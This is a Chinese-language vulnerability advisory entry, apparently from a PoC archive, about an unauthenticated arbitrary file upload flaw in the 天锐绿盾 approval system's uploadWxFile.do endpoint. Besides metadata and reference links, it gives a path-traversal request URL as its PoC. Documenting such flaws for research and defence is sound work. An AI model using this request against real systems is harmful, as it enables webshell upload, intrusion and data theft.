---
title: 天锐绿盾审批系统 uploadWxFile.do 存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-07-29'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9801.html
biupoc_url: https://poc.biu.life/ti/HX6ezpZYoVS-suVYdleHo41ljBeJ7xJJOUQBCrunSDrkxm9ZXY1tKzj2myQpHB3XDw0qu17FIwl_xjFa2s4ZALwMjrKHmWKiMRL32XA1pB7LEHusaZH13WgrZvQebDy7Fkw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
- https://mrxn.net/jswz/trwfe-uploadWxFile-rce.html
- https://cn-sec.com/archives/4936606.html
- https://wiki.shikangsi.com/post/5975/
- https://ddpoc.com/DVB-2025-9801.html
- https://x1lys.github.io/2025/12/01/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9FuploadWxFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E4%BB%A3%E7%A0%81%E5%88%86%E6%9E%90%E5%A4%8D%E7%8E%B0/
- https://www.tutusec.com/2654.html
---

# 天锐绿盾审批系统 uploadWxFile.do 存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HX6ezpZYoVS-suVYdleHo41ljBeJ7xJJOUQBCrunSDrkxm9ZXY1tKzj2myQpHB3XDw0qu17FIwl_xjFa2s4ZALwMjrKHmWKiMRL32XA1pB7LEHusaZH13WgrZvQebDy7Fkw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-07-29
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 uploadWxFile.do存在任意文件上传漏洞，未经身份验证的攻击者可通过该接口上传任意文件，webshell获取主机权限，可能导致企业数据泄露和安全风险。

## PoC

```http
/trwfe/file/updateCancelWMVal.do/../../config/uploadWxFile.do
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-uploadwxfile-do-存在任意文件上传漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-uploadwxfile-do-存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9801.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
- https://mrxn.net/jswz/trwfe-uploadWxFile-rce.html
- https://cn-sec.com/archives/4936606.html
- https://wiki.shikangsi.com/post/5975/
- https://ddpoc.com/DVB-2025-9801.html
- https://x1lys.github.io/2025/12/01/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9FuploadWxFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E4%BB%A3%E7%A0%81%E5%88%86%E6%9E%90%E5%A4%8D%E7%8E%B0/
- https://www.tutusec.com/2654.html
